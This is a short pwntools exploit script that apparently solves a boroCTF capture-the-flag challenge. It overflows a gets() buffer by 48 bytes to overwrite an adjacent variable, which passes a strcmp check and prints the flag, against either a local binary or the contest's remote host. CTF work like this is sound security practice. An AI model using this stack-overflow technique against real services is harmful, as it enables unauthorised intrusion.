#!/usr/bin/env python3
from pwn import *
import sys

context.binary = ELF("/work/handout/chal_extracted/chal", checksec=False)

if len(sys.argv) > 1 and sys.argv[1] == "remote":
    io = remote("1xgu8bd1niap.boroctf.com", 34069)
else:
    io = process("/work/handout/chal_extracted/chal")

# non_constant @ rbp-0x90, constant @ rbp-0x60 -> 48 bytes gap
payload = b"A" * 48 + b"boroCTF\x00"

io.recvuntil(b"> ")
io.sendline(b"2")              # change -> gets(non_constant)
io.recvuntil(b"> ")
io.sendline(payload)
io.recvuntil(b"> ")
io.sendline(b"1")              # check -> strcmp(constant,"boroCTF")==0 -> print flag

io.recvuntil(b"!\n")           # "nc constant!\n"
flag = io.recvline(timeout=5)
print(flag)
io.interactive()
